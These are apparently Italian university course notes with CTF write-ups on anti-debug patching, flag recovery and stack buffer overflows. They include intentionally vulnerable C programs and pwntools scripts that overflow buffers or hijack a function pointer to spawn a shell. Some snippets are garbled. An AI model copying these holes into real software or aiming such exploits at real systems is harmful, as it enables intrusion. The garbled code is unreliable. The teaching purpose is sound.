Ci viene dato un file “debugmenot” senza estensione, sempre da esaminare ed analizzare con IDA. Si noti che questa non è tanto una challenge, ma un’implementazione diretta in C per effettuare tutti i controlli anti-debug. Deriva da GitHub, come visibile da qui: https://github.com/kirschju/debugmenot *Debugmenot* contiene un set di test per rilevare se *gdb* è in esecuzione, cose che teoricamente dovrebbero aver fatto capire a lezione. In pratica, sono tutti i test scritti sopra, come visibile da qui sotto:

![Image on page 164, not described yet](images/354af5a8f911.webp)

Inoltre, *ldhook* sembra essere rotto come test, in quanto fallisce anche senza debugger collegato.

![Image on page 164, not described yet](images/989111a86809.webp)

Quando lo si esegue con debugger regolare, giustamente i controlli falliscono:

![Image on page 164, not described yet](images/8de6507d3bc8.webp)

L'obiettivo è disabilitarli tutti. Dando un’occhiata al *main* dal disassembler, abbiamo il controllo di tutte le funzioni di test e una funzione di stampa dei relativi risultati:

![Image on page 165, not described yet](images/5de78a84b267.webp)

L’idea potrebbe essere di rimuovere queste funzioni o inserire una serie di NOP, ma avrebbe poco senso ai fini del programma; dobbiamo disabilitare tutti i test e vedere PASS a ciascuno di questi, come richiesto espressamente dalla consegna, non tanto eliminarli.

Dando anche un’occhiata a funzioni varie come *print\_avalaible\_tests*, non risulta nulla di particolarmente utile; una serie di chiamate, spostamenti di registri, xor e confronti. Notiamo comunque una serie di XOR sugli stessi registri (rax, rbx, etc.).

Possiamo notare che nel punto in cui si carica il programma, aprendolo con IDA, notiamo che esiste un punto che testa i risultati, stampando UNKNOWN se il risultato è 0, FAIL se il risultato è 2, PASS se il risultato è 1 e segnala un bug per risultati diversi. La chiamata ai test viene eseguita chiamando il puntatore in *\[rbx\]* e il risultato viene memorizzato in *eax*.

![Image on page 165, not described yet](images/8d4cd888cf97.webp)

All’interno di questi branch, sussiste un controllo *jz*; ciò presuppone che andiamo nel ramo SUCCESS quando notiamo che la funzione ritorna 0. Un’idea potrebbe essere di applicare una patch manualmente a ciascuna funzione e fare in modo ritorni 0.

Un’idea delle modifiche completa che segue questa idea sta dal buon Augusto: https://github.com/augustozanellato/Cybersec2021/tree/master/20211119\_Debugging/4\_debugmenot Tutti i controlli vengono fatti all’interno delle funzioni *detect*.

Si segua precisamente questo ordine delle modifiche da fare (usare nella Hex View la shortcut ALT+B, selezionare “Find all Occurrences” e operare tutte le sostituzioni delle sequenze di byte listate):

- 74 15 diventa 74 13 (je 199c diventa 1e 199a , la sola occorrenza in *detect,* non quella contenuta dentro una funzione di sistema \[*init* e/o qualcosa del genere\])
- I vari b8 01 00 00 00 diventano b8 00 00 00 00 (mov 0x1, eax diventa mov 0x0, eax) dentro detect\_0 e detect\_1, totale 2 occorrenze)
- 0f 46 c2 diventa 31 c0 90 (cmovbe edx, eax diventa \[xor eax, eax & nop\] (sola occorrenza dentro detect 0)
- La prima 41 0f 44 c5 diventa 31 c0 90 90 (cmove %r13d,%eax diventa \[xor eax, eax & nop & nop\]) si trova dentro detect\_1
- La seconda 41 0f 44 c5 diventa 0f 44 c0 90 (cmove %r13d,%eax diventa \[move %eax,%eax & nop\]) si trova sempre dentro detect\_1
- I vari 01 c0 diventano 31 c0 (add eax, eax diventa xor eax, eax) (tre occorrenze in detect\_1 e in detect\_5)
- b8 02 00 00 00 diventa b8 00 00 00 00 (mov 0x2, eax diventa mov 0x0, eax) (una sola sequenza, dentro *detect\_2*)
- 44 89 e8 diventa 31 c0 90 (mov r13d,eax diventa \[xor eax, eax & nop\], dentro *detect\_3* - ba 02 00 00 00 diventa ba 00 00 00 00 (mov 0x2,edx diventa mov 0x0, edx) dentro *detect\_4*

Un totale di 13 cambiamenti (23 patch totali). Si nota sia eseguendo il file con/senza debugger che funziona passando tutti i controlli se fatto esattamente in questa maniera. Altrimenti, riprendere l’eseguibile prima di tutte le modifiche e riprovare.

Tuttavia, è sufficiente applicare una patch al programma una volta, dato che i test sono chiamati in un unico punto e i test PASS/FAIL sono fatti nella stessa posizione, basta fare in modo il valore di ritorno della funzione di test sia 0. In altre parole, dopo la chiamata *ptr \[rbx\]*, *eax* deve essere 0. In questo modo supereremmo ogni prova. Sfortunatamente, non abbiamo spazio per impostare *eax* a 0 prima di *cmp eax,* *1*. Inoltre, non possiamo semplicemente rimuovere la chiamata *ptr\[rbx\]*, poiché la chiamata precedente *\_printf\_chk\_ptr* imposta *eax* su un valore solitamente diverso da 0.

Invece, possiamo sostituire la chiamata *ptr \[rbx\]* con un'istruzione che imposta *eax* su 0.

Guardando la Hex View, l'istruzione di chiamata utilizza due byte (*FF 13*). Come possiamo impostare *eax* su 0 con due byte? Un modo semplice è copiare l'istruzione sopra *xor eax,eax* che imposta *eax* a 0 con soli due byte (31 C0).

Per questo, è sufficiente eseguire la patch all’interno del main.

Si va nella Hex View, si clicca “Search” e poi “Sequence of Bytes” e poi si inserisce FF 13. Fatto questo, si va a sostituire FF 13 con 31 C0 (l'istruzione xor eax, eax) e salvare. Sono quelli evidenziati:

![Image on page 166, not described yet](images/b8c129012494.webp)

Testando i risultati con debugger, tutti i controlli passano; si nota che questo funziona in quanto già tutti gli altri controlli ad eccezione di *ldhook* passano, quindi può essere necessaria una modifica sola.

![Image on page 167, not described yet](images/9c2042b4b49b.webp)

5) Get It: Testo e Soluzione

Testo

*Open and read the flag!*

Viene dato un file senza estensione “getit”, come sempre da esaminare ed analizzare.

Eseguendolo, in particolare, non succede nulla.

Soluzione

Eseguendo *strings getit*, già si nota qualcosa di strano:

![Image on page 167, not described yet](images/3302d57726d1.webp)

Possiamo ad esempio aprire il file con IDA ed ispezionarlo.

![Image on page 167, not described yet](images/f291197ad60f.webp)

Possiamo vedere che il programma inizia con uno *strlen* ed esegue un paragone con *rbx*, inizialmente 0. Si noti lo spostamento della stringa S che ha come offset una stringa random; fatto questo, sposta un po’ di 167 registri, carica un file, lo scrive sotto forma di stringa con una serie di asterischi e chiama la *fprintf*. Facendo doppio clic nella IDA View sulla stringa “c61b68366edeb7bdce3c6820314b7498”, si nota che esiste

```
una stringa sotto forma di flag: SharifCTF{????????????????????????????????}
```

Fino ad ora, abbiamo due variabili che vengono lette, caricate e spostate: “s” e “t”.

Dopo alcune operazioni, viene valorizzato e ci *sta add \[rbp + var\_40\],* 1, che viene spostato in *rbx* (quindi, aggiunge 1). Questo è un ciclo, che va da 0 alla lunghezza della stringa *s*. Al termine del ciclo, c'è un secondo ciclo che lavora con i file e quindi il programma termina. Iniziamo ad analizzare il primo ciclo. Possiamo vedere che abbiamo una stringa *s*, e ad ogni iterazione l'indice di iterazione contenuto in *rbp+var\_40* viene aggiunto a *0Ah* e poi spostato in *eax*.

Questo valore viene utilizzato come indice della stringa s. Il carattere viene raccolto, trasformato con qualche operazione e memorizzato in un'altra stringa t con l'istruzione *t\[rax\], cl*. Non abbiamo davvero bisogno di capire cosa sta facendo il ciclo; possiamo semplicemente mettere un breakpoint a questa istruzione per vedere come viene popolata la stringa *t*. Guardando nella memoria, possiamo vedere che la stringa è nel formato SharifCTF {??????????????????????}, e ad ogni iterazione un nuovo carattere sostituisce un '?'.

Quindi, se si inserisce un punto di interruzione in corrispondenza di tale istruzione e si esegue un ciclo di 32 volte, si vedrà il flag popolarsi a ogni iterazione, ottenendo quello finale:

```
SharifCTF{b70c59275fcfa8aebf2d5911223c6589}
```

Diversi altri approcci al solito CTFtime: https://ctftime.org/task/3199

Soluzione alternativa 1

Usando la funzione *ltrace* (*library trace,* che traccia le chiamate di libreria) installabile a parte come segue: https://command-not-found.com/ltrace

Caso Ubuntu: *sudo apt install ltrace*

In particolare, sull’output vediamo quanto segue:

![Image on page 168, not described yet](images/1c1b6b1e5c95.webp)

![Image on page 169, not described yet](images/2dd98dcea673.webp)

In particolare, come si vede, apre il file con la flag ed esegue una sostituzione carattere per carattere, mettendo tutti i “?” al posto della flag che si vede essere anche in parte in chiaro.

Alla fine di tutte le sostituzioni, viene chiuso il file e rimosso:

![Image on page 169, not described yet](images/0e55037e63a2.webp)

Mettiamo un break proprio prima della chiamata di *remove*.

Come possiamo vedere sopra, abbiamo la funzione *fopen* per un file */tmp/flag.txt*, ma alla fine dell'output abbiamo la funzione *remove* per sbarazzarci del file. Apriamo quindi il file in *gdb* ed eseguiamo un dump del disassembler del main con *disas main*. Si noti che l’ultima istruzione eseguita prima di *remove* sarebbe *fclose*.

![Image on page 169, not described yet](images/0f3c994b162b.webp)

Creiamo il breakpoint all’indirizzo di *fclose* (*b\* 0x00000000004008bc*) ed eseguiamo il file (*r*).

Come si vede, memorizza un file in “tmp/flag.txt”:

![Image on page 169, not described yet](images/f97c4eea13b9.webp)

Proviamo quindi ad aprirne il contenuto nella shell (*shell cat /tmp/flag,txt*), ma senza successo:

![Image on page 170, not described yet](images/111f1162b503.webp)

Tornando alla *ltrace*, proviamo invece a considerare la parte iniziale del codice. Dopo le singole sostituzioni di caratteri, viene aperto il file, stampato il contenuto sostituito e poi si usa la funzione *strlen* per controllare la flag.

Nell'output di *ltrace* abbiamo una chiamata a strlen subito dopo la *fprintf:* *fopen("/tmp/flag.txt", "w") = 0x8f8010* *fprintf(0x8f8010, "%s\\n", "\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*"...) = 44* *strlen("SharifCTF{b70c59275fcfa8aebf2d59"...) = 43*

Quindi, disassembliamo nuovamente il main e mettiamo un breakpoint sulla funzione *strlen* (non quella iniziale, in quanto stampando con *x/s* il contenuto delle singole variabili si vede la stringa SharifCTF con vari caratteri “???” ma dopo aver aperto il file e prima di richiamare il main:

![Image on page 170, not described yet](images/d75b28f4695a.webp)

Indirizzo *0x0000000000400824 (b\* 0x0000000000400824)*

Si nota così facendo che si ottiene già il contenuto della flag:

![Image on page 170, not described yet](images/b11bf2a5a080.webp)

Alternativamente, eseguendo *x/s 0x6010e0* si vede subito il contenuto propriamente caricato nella memoria:

![Image on page 170, not described yet](images/4d8a76b98d21.webp)

Soluzione alternativa 2

Vedendo che il file flag.txt viene generato passo dopo passo, si potrebbe semplicemente aspettare che il file venga interamente generato e, all’ultima chiamata dell’istruzione *fseek*, reindirizzare alla funzione main. Quindi, guardando la seconda *fseek*:

![Image on page 171, not described yet](images/b603b93a0374.webp)

![Image on page 171, not described yet](images/97551f04f877.webp)

Il salto, con opcode e8, viene patchato nella seguente maniera:

![Image on page 171, not described yet](images/9727e7b1ef6b.webp)

Quindi, piazzando un breakpoint prima di *remove*, che serve a togliere quanto generato, si vede tutto:

- b\* remove
- r
- shell cat /tmp/flag,txt

![Image on page 171, not described yet](images/7787f86eac95.webp)

Soluzione alternativa 3

SI può notare che dopo alcune comparazioni di stringhe si salta al main.

Se mettessimo un breakpoint in corrispondenza di tale istruzione, potremmo vedere il contenuto della stringa popolata dopo tutte le iterazioni:

![Image on page 171, not described yet](images/ee152625c3cd.webp)

Quindi: b\* 0x000000000040082c – r.

![Image on page 171, not described yet](images/37c95102d4a1.webp)

05/12/2022 - Lezione 14: Intro al PWNING (Pier Paolo Tricomi)

Il termine pwning è stato creato accidentalmente dall'errore di scrittura di "own" nella progettazione di videogiochi a causa della vicinanza della "O" e della "P" sulla tastiera. Implica la dominazione o l'umiliazione di un rivale, usato principalmente nella cultura dei videogiochi basata su Internet per deridere un avversario che è stato appena sconfitto sonoramente (ad esempio, "You just got pwned!"). In questo caso, vogliamo dominare il programma/processo vittima, sfruttando la corruzione della memoria; quindi, modificare un processo della memoria un modo che il programmatore non intendeva; *se controlliamo la* *memoria, controlliamo il processo*.

Alcuni esempi di corruzione della memoria (e relative vulnerabilità) seguono:

- Malware
- Morris (1988!), CodeRed, Blaster, Sasser, Conficker. Più recentemente, StuxNet e WannaCry
- Può essere utilizzato per attaccare servizi remoti e applicazioni utente
- Esposti a dati non attendibili
- Sblocco dei dispositivi
- Root di Android, jailbreak di iOS, console di gioco
- Buffer overflow
- I dati scritti in un buffer corrompono i valori dei dati negli indirizzi di memoria adiacenti al buffer.
- Accessi out of bounds
- Superamento dei limiti dell'array per accedere a memoria non assegnata all'array
- Formato delle stringhe
- I dati inviati di una stringa di input vengono valutati come un comando dall'applicazione.
- Dangling pointers(ad esempio, use-after-free)
- Il riferimento alla memoria dopo che è stata liberata può causare l'arresto del programma.
- Confusione dei tipi (type confusion)
- Codice che non verifica il tipo di oggetto che gli viene passato e lo utilizza alla cieca senza effettuare il type-checking.

Ci sono due sottoclassi principali:

- Gli attacchi ai dati non controllati (Non-Control Data Attacks) manipolano lo stato e i dati dell'applicazione.
- Gli attacchi Control-Flow (al flusso di controllo) manipolano il flusso di esecuzione.

Trovare una vulnerabilità è solo il primo passo.

La corruzione incontrollata della memoria provoca tipicamente un crash (ad esempio, SIGSEGV).

È necessario trasporre la vulnerabilità in qualsiasi cosa si voglia fare: questo processo si chiama exploitation. Noi vediamo la memoria come sequenza di byte e ciascun byte è identificato da un indirizzo. Grazie alla *memory protection*, aree di memoria possono essere marcate come leggibili, scrivibili ed eseguibili. I tipi in memoria non esistono, infatti sono solo astrazioni su range di byte (ad es. gli interi e i puntatori sono di tipo little-endian su x86 e gli array sono elementi contigui).

Alcuni linguaggi non controllano i limiti degli array (array bounds); se il programmatore non controllasse questi limiti, potrebbe scrivere dati al di fuori dei bounds e generare dei buffer overflow.

Infatti, il programma copia gli input dell’utente in un buffer di dimensione fissa a 32 byte, verificandosi un overflow come segue:

![Image on page 173, not described yet](images/d9b4b974fe0d.webp)

![Image on page 173, not described yet](images/4973d6e572b2.webp)

![Image on page 173, not described yet](images/e46f7cd6280b.webp)

Vediamo un esempio di *auth overflow*: vediamo un codice con un buffer di caratteri per la password ed un flag di autenticazione; se il buffer della password è OK, allora la flag di autenticazione sarà impostato ad 1.

![Image on page 173, not described yet](images/1e233a86b271.webp)

Particolare attenzione alla line adi codice che contiene la *scanf*.

Quello che succede nel buffer segue:

![Image on page 173, not described yet](images/018dc74c7f9f.webp)

Nota per l’allineamento/align: Il codice che viene eseguito su confini WORD o DWORD viene eseguito più velocemente perché il processore recupera parole (D)intere. Pertanto, se le istruzioni non sono allineate, si 173 verifica uno stallo durante il caricamento. Se viene recuperata una (D)word che contiene solo un un “pezzo” di istruzione, viene comunque interpretata come un’istruzione e può causare errori o crash. Quindi, scriviamo in little endian sul buffer e il controllo di autenticazione ritorna 65; buffer overflow

![Image on page 174, not described yet](images/5ffe0ba01965.webp)

![Image on page 174, not described yet](images/92a5992afc3d.webp)

Grazie ad un semplice superamento dei caratteri dell’array, il gioco è fatto; l’accesso è garantito. In C, qualsiasi cosa diversa da 0, è *true* (booleano).

Strumenti utili per questo:

- Ida/radare2 o gdb/peda-gdb (versione di gdb chiamata Python Exploit Development Assistance) https://github.com/longld/peda
- Pwntools (libreria Python) e annessi tutorial https://github.com/Gallopsled/pwntools-tutorial http://docs.pwntools.com/en/stable/

Segue una demo, nella cartella omonima. In questa, ci sono tre file, uno script Python, un file C e un file binario (questi ultimi hanno come “authOF”). In particolare, esaminiamo il codice della funzione C, vulnerabile sfruttando il fatto che non viene controllata la lunghezza dell’input immesso (rispetto all’array di caratteri):

```
#include <stdio.h>
#include <stdlib.h>
int check_authentication() {
        int auth_flag = 0;
        char password_buffer[16];
        printf(“Enter password\n”);
        scanf(“%s”, password_buffer);
        /* password_buffer ok? => auth_flag = 1 */
        return auth_flag;
}
int main(int argc, char* argv[]) {
        if (check_authentication())
            {
               printf(“Oh you got me! Here the flag: FLAG{PwNiNg_Is_FuN_xD}\n”);
            }
         else
            {
                printf(“Password not valid!\n”);
            }
         return 0;
```

Come si vede, poi, l’esecuzione del programma porta ad entrare comunque grazie al buffer overflow:

![Image on page 175, not described yet](images/3d04d5543665.webp)

In alternativa a IDA, usiamo radare, strumento a linea di comando per analizzare lo stesso programma. Per eseguirlo, possiamo semplicemente scrivere *r2 authOF*.

Usiamo poi il comando *pdf*, che significa *Print Disassembled Function,* quindi in pratica usa il disassembler su una generica funzione usata in input. In questo caso, eseguiamo *pdf @main*.

![Image on page 175, not described yet](images/62eca039431e.webp)

Similmente, analizziamo la funzione *check\_authentication*:

![Image on page 175, not described yet](images/3d3a729bf5a3.webp)

Con *gdb-peda*, eseguiamo le solite cose con il normale *gdb*:

- *gdb authOF*
- *b\* main*
- *run*

Con questa versione di GDB possiamo anche vedere cosa c’è nei registri, il codice e le istruzioni lette ora e cosa sta succedendo nello stack. Vediamo cosa succede in memoria per la funzione *check\_authentication* con il comando *disas check\_authentication*.

![Image on page 175, not described yet](images/89c3497c9c30.webp)

Mettiamo un breakpoint subito dopo la scanf con *b\* 0x55555555519d*, eseguiamo il programma (si ferma al breakpoint del main), usiamo *c* (per dire *continue*) ed arriviamo al secondo breakpoint, dove ci chiede di 175 inserire la password. Inseriamo una password, poi vediamo quello che c’è in memoria.

Ora vediamo che abbiamo inserito le variabili e siamo all’inizio del buffer:

![Image on page 176, not described yet](images/92d0d0c9cc16.webp)

Si noti che:

- l’istruzione *mov DWORD PTR* con *0x0* come

```
argomento corrisponde a int auth_flag = 0;
```

- l’istruzione dopo è il caricamento della stringa - carichiamo i parametri e in particolare la stringa inserita (rip+0xe80) oppure il buffer (rip-0x20) - il valore di una funzione di ritorno va sempre in *eax* e dopo la scanf questo accade

Inseriamo un breakpoint esattamente prima e dopo della *scanf* con *b* che sta per breakpoint e l’asterisco che indica l’indirizzo.

![Image on page 176, not described yet](images/6fc5e4336498.webp)

Inserendo *c* che sta per continue, viene visualizzato *Enter password*, più il contenuto di tutti gli altri registri. Per esempio, vediamo il contenuto in byte del contenuto in *rbp-0x4*, che fa vedere il contenuto della flag di autenticazione, cioè 0:

![Image on page 176, not described yet](images/18a8b69340d9.webp)

Ora vogliamo vedere il contenuto del registro *rbp* in formato 32 byte stampando il contenuto dell’indirizzo, nel punto 0x20, cioè dove abbiamo inserito i nostri dati. In questo caso, abbiamo del trash impostato più dei byte a 0 che sono quelli che ci interessano.

![Image on page 176, not described yet](images/b018b4fc3539.webp)

Premendo *c* un’altra volta, richiede il nostro input. Inserendo 29 caratteri e rieseguendo il comando, vediamo che tutto è stato sovrascritto con “0x41” che corrisponde alla lettera maiuscola “A” in ASCII:

![Image on page 176, not described yet](images/b4dafaa12739.webp)

Alla locazione 0x4, invece, è stato messo 0x41:

![Image on page 176, not described yet](images/e31b388f50f2.webp)

L’ordine delle istruzione è importante; se nel codice presentato sopra ci fosse stato prima *password\_buffer* e poi *auth\_flag*, l’attacco non sarebbe stato possibile.

Avendo eseguito un buffer overflow, continuando con *c*, l’esecuzione termina facendoci entrare correttamente:

![Image on page 177, not described yet](images/d746a3a472a1.webp)

Molto consigliata la libreria *pwntools*, attraverso la quale scrivendo un semplice codice Python, è possibile iniettare un codice. In questo caso, si può usare per eseguire lo stesso buffer overflow prendendo il file binario di ingresso, poi quando la funzione riceve input, tramite la funzione *sendline* mandiamo il nostro payload modificato.

Per installarla *pip install pwntools*

Basta quindi mandare un qualsiasi payload più grande di 16 e lo stack riporta la vulnerabilità su *check\_authentication*(), facendoci vedere la flag.

![Image on page 177, not described yet](images/2749e213bbf6.webp)

Tramite una variabile che salva tutto il contenuto ottenibile dall’output del programma, *msgout*, arriviamo correttamente al risultato, come si vede da:

![Image on page 177, not described yet](images/203c8585a91c.webp)

Questa idea funziona bene per payload complicati, dove vogliamo inserire codice in buffer senza dover modificare grosse porzioni di memoria e toccare l’assembly ogni volta.

Per quanto riguarda gli esercizi:

1) A password is required to access. Do we really need it?

2) How's the josh?

3) Comparing strings in assembly is an hard task for java n00bs.

(ricordarsi sempre di fare tasto dx sui file binari ELF e renderli “Eseguibile” oppure di eseguire *chmod u+x* *nomefile*)

1) No Rop: Testo e Soluzione

Testo

*A password is required to access. Do we really need it?*

Ci vengono dati nella stessa cartella un file binario, un file C ed un makefile.

Soluzione

Il contenuto del file .c è il seguente:

```
#include <stdio.h>
#include <string.h>
int main(void)
{
    int pass = 0;
    char buff[8];
    printf(“\n Enter the password : \n”);
    gets(buff);
    if(pass)
    {
```

*/\* Now Give root or admin rights to user\*/*

```
        printf (“Correct password! \nFlag={hello_world_pwn}\n”);
    }
    else{
      printf(“Wrong password. Status%d\n”, pass);
    }
    return 0;
}
```

Questa sfida affronta i classici attacchi di buffer overflow che mirano a corrompere i valori delle variabili di un programma. Ci viene chiesto di raggiungere l’istruzione *print\_flag* alla riga 18 e, per eseguirla, la variabile pass deve essere “true”. Esaminando anche il binario con IDA, vediamo ad esempio che la variabile *pass* è 8 caratteri. L’attacco buffer overflow si compie inserendo più di 8 caratteri, almeno 9 fanno ottenere la flag. Uno script pwntools che manda un payload \> 8 caratteri risolve equivalentemente il problema.

![Image on page 178, not described yet](images/b3e513ca58d2.webp)

uno script *pwntools*:

![Image on page 179, not described yet](images/39320994f96b.webp)

2) Enc Pwn 0: Testo e Soluzione

Testo

*How is the Josh?*

Nella stessa cartella, abbiamo un file “flag.txt”, un file binario “pwn0” ed un file C omonimo.

Soluzione

Come al solito, dobbiamo rispondere alle seguenti domande:

1. Qual è l’obiettivo dell’esercizio?

2. Qual è il punto di ingresso che ci permette di raggiungere il nostro obiettivo?

Come prima, apriamo immediatamente il file C ed ispezioniamo il codice.

```
#include<unistd.h>
#include<stdio.h>
#include<string.h>
void print_flag(){
        system(“cat flag.txt”);
}
int main(){
         char josh[4];
        char buffer[64];
        setvbuf(stdout,NULL,_IONBF,0);
        printf(“How’s the josh?\n”);
         gets(buffer);
        if(memcmp(josh,”H!gh”,4)==0) {
                printf(“Good! Here’s the flag\n”);
                  print_flag();
          } else {
                 printf(“Your josh is low!\nBye!\n”);
            }
         return 0;
}
```

L’obiettivo è quello di chiamare la funzione *print\_flag*, definita sulla riga 5:

```
void print_flag(){
        system(“cat flag.txt”);
}
```

Si nota che il codice inizializza due array di caratteri, setta correttamente il buffer presente, usa la funzione *gets* e usa la funzione *memcmp*, che compara i primi 4 byte delle due stringhe indicate: se avviene correttamente, si salta a *print\_flag()*, altrimenti, viene stampa la stringa d’errore.

Tuttavia, questo non può accadere durante il normale flusso di esecuzione.

Quello che possiamo fare è osservare che la variabile *josh* dovrebbe essere posizionata sopra il buffer sullo stack frame e, poiché la funzione gets ci consente di sovrascrivere lo stack, possiamo pensare di inserire “H!gh” durante un attacco di overflow del buffer.

Disegniamo lo stack:

```
● Indirizzo di ritorno (4 byte);
● Puntatore di base (4 byte);
● Josh (4 byte);
```

- Buffer (64 byte).

N.B.: il programma è stato compilato per un’architettura a 32 bit (cioè i registri sono di 4 byte). Possiamo vederlo aprendo un terminale e digitando “*checksec --file=./pwn0*” che produce il seguente output (se si vuole usarlo, deve essere installato https://command-not-found.com/checksec

![Image on page 180, not described yet](images/1aef16d32559.webp)

Abbiamo tutti gli ingredienti per scrivere uno script *pwntools*, che viene sempre usata per scrivere uno script python e risolvere varie challenge di questo tipo. In particolare, scriviamo un codice che considera la dimensione dei due array di caratteri (la stringa *josh* e il buffer), li somma ed esegue correttamente stampando un messaggio. *from pwn import \** *garbage = "A"\*64 \#64 bytes of garbage* *josh = "H!gh*" *\#4 bytes of josh* *garbage += josh* *p = process("./pwn0") \#run the program* *p.sendline(garbage) \#send the payload* *out = p.recvall() \#receive the output* *print('Output: ', out) \#print the output*

Tutto ciò che viene fatto è letteralmente iniettare una stringa di 64 caratteri e 4 e provare ad eseguire un overflow del buffer presente, cosa che funziona bene.

Infatti, sfrutta la totale vulnerabilità della funzione *gets*, che non controlla i limiti della stringa.

L’esecuzione dà con successo la flag:

![Image on page 180, not described yet](images/7eb3e2774787.webp)

3) Java: Testo e Soluzione

Testo

*Comparing strings in assembly is a hard task for java n00bs.*

Ci vengono dati un file “flag.txt”, un file binario “java” senza estensione ed un file C “java” (di cui si riporta il contenuto):

```
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <stdlib.h>
```

*struct programmer\_t*

```
{
    char favourite_lang[32];
    void (*call)();
};
typedef struct programmer_t programmer_t;
void python()
{
    printf("Maybe you want a python shell...\n");
    sleep(3);
    execlp("/bin/sh", "/bin/sh", "-c", "echo 'python shell'", NULL);
}
void bash()
{
    printf("Opening bash shell...\n");
    sleep(3);
    printf("are you sure you don't prefer java?\n");
    if(rand() != 328347) return;
    // if only there was a way to jump here...
    execlp("/bin/sh", "/bin/sh", NULL);
}
void nothing()
{
    execlp("/bin/sh", "/bin/sh", "-c", "", NULL);
}
int main(int argc, char** argv)
{
    programmer_t user = {0};
    printf("Enter your favourite programming language: ");
    fflush(stdout);
    int i = 0;
    char c;
    while ((c = getchar()) != '\n')
        user.favourite_lang[i++] = c;
    if(!strncmp(user.favourite_lang, "java", 4)) {
```

*printf("Just another Java noob...\\n");*

```
    else if (!strncmp(user.favourite_lang, "python", 6)) {
        user.call = python;
    }
    else if (!strncmp(user.favourite_lang, "bash", 4)) {
        user.call = bash;
    }
    else {
        user.call = nothing;
    }
    if(user.call) user.call();
    return 0;
}
```

Soluzione

Il codice dato è un programmino che richiede una semplice interazione, inserendo il proprio linguaggio preferito. Diamo un occhio al codice:

- abbiamo una struct *programmer\_t* che prender un array di caratteri di 32 elementi ed esegue una chiamata; definisce poi una variabile dello stesso tipo struttura
- una funzione *python* che, quando si inserisce “python”, esegue uno sleep di 3 secondi e poi invoca una stampa “python shell” sulla shell
- una funzione *bash*, che sembra la più interessante. Esegue uno sleep e controlla che la funzione *rand* sia diversa da un numero molto alto; da notare il commento per saltare direttamente in quel punto
- una funzione *nothing* che non fa nulla se non mandare in stampa una stringa vuota
- l’interazione col programma avviene prendendo il carattere e controllando sia diverso da “a capo/invio”. A quel punto, eseguendo, decide se chiamare *java, python* oppure *bash* con relative funzioni.

![Image on page 182, not described yet](images/70c468f350c1.webp)

Diamo un occhio con il solito *gdb-peda* alla funzione bash. Essa chiama le varie funzioni, ma a noi come detto serve ragionare su *rand* o su *bash* e capire come saltarvi. In particolare, saltiamo all’istruzione “*0x00000000004007a2*”, cioè “*bash*”:

Notiamo che a noi interessa andare oltre la chiamata *jne*, tale da eseguire il resto del programma e caricare gli indirizzi giusti eseguendo poi *bash*. Data questa falla, non essendoci controlli sull’input, nuovamente eseguiamo un overflow del buffer per saltare a *bash*, che ha un offset di \[0x32\] dall’inizio della funzione. L’altra particolarità da notare subito è questa strana chiamata guardando il codice:

```
if(user.call) user.call();
```

Quindi, quello che ci sta comunicando è che la funzione chiama in overflow sé stessa basata sull’input che diamo in quel momento; in questo contesto, può essere solo *favourite\_lang*.

Ragioniamo sempre con lo stack:

```
return address (8 byte)
```

*base pointer (8 byte)* *user.call (8 byte)* *user.favourit\_lang (32 byte)*

Guardando bene il codice, notiamo che *user.call* viene sovrascritta in tutti i casi tranne quando inseriamo la stringa *java*. Abbiamo tutti gli ingredienti per scrivere lo script Python con *pwntools*. *from pwn import \** *target = p64(0x4007a2)* *payload = b'java' + b'A'\*(28) + target* *payload = payload.encode("ascii")* *msgin = payload + target* *p = process("./java")* *p.sendline(payload)* *p.interactive()*

In questo modo, usando la libreria *pwn*, iniettiamo un attacco overflow e riusciamo a inserire tranquillamente comandi di sistema per recuperare la flag:

![Image on page 183, not described yet](images/d659ae813dc6.webp)

Strumenti utili di analisi alternativi: Radare2 – Ghidra

Installazione di Radare2 Ubuntu aggiornata al 2022:

- git clone https://github.com/radareorg/radare2
- cd radare2/sys
- chmod +x install.sh
- sh install.sh

Sulla VM degli assistenti: *sudo snap install --devmode --edge radare2*

Installazione di Ghidra per Ubuntu:

- wget 'https://github.com/NationalSecurityAgency/ghidra/releases/download/Ghidra\_10.0.1\_build/ghidra\_10.0.1\_PUBLIC\_20210708.zip' - unzip ghidra\_10.0.1\_PUBLIC\_20210708.zip
- sudo apt install default-jdk
- Andare nella cartella scaricata (ci vuole un po’), ad esempio scritta come “ghidra\_10.0.1\_PUBLIC” - Per Linux, eseguire *chmod +x ghidraRun - ./ghidraRun*
- Per Windows, eseguire con doppio clic *ghidraRun.bat*
- Occorre creare un nuovo progetto (usato per importare di volta in volta i file e disassemblarli) - File – New Project – Non shared project – (Inserire un nome) – Finish
- Per importare file File – Import file – Select file to import
- Se il file non venisse importato, ricordarsi di usare esattamente la JDK 11 oppure la JDK 17, altrimenti non funziona
- Darà come errore su Windows ad esempio: “unexpected loader exception from old-style dos executable”. Risolvere con la JDK 11/17 oppure eseguendo come amministratore - Sul file importato, trascinare l’icona del drago, nota come CodeBrowser
- Cominciare a smanettare

## Lezione 15: Shellcode (Pier Paolo Tricomi)

Lo stack contiene informazioni che tengono traccia del flusso di controllo del programma.

L'overflow di un buffer situato sullo stack potrebbe permetterci di dirottare il flusso verso il punto in cui vogliamo.

Vediamo nel dettaglio lo stack x86:

![Image on page 184, not described yet](images/fc3ef8aa3000.webp)

Il primo punto è la chiamata della funzione *foo()*, invocata dal main e viene riservato lo stack per essa. Ricordiamo che lo stack viene svuotato nel modo inverso rispetto al quale viene riempito. Quando salviamo l’indirizzo di ritorno, eseguiamo indirezioni rispetto al base pointer

![Image on page 184, not described yet](images/736a2c221227.webp)

Successivamente, la funzione *foo()* chiama la funzione *bar()* il cui indirizzo di ritorno è sullo stack pointer.

![Image on page 184, not described yet](images/5286a637f401.webp)

Tra gli indirizzi dei metodi locali, serve considerare la chiamata del metodo *bar()*, la quale possiede poi l’indirizzo di ritorno rispetto alla funzione *foo()* invocata dal main. Per pulire la memoria, abbassiamo il base pointer

Ogni volta salviamo prima l’indirizzo di ritorno, poi il base pointer e infine le variabili locali.

Deallocato il metodo nello spazio locale, rimangono il metodo *foo()* con un frame a lui dedicato ed il main, 184 per poi usare il return address verso il main e infine terminare l’esecuzione.

Vediamo l’esempio di uno *stack overflow*, con l’esempio di un programma che copia l'input dell'utente in un buffer di 32 byte di dimensioni fisse (con tre input diversi):

![Image on page 185, not described yet](images/42fc7dd6942a.webp)

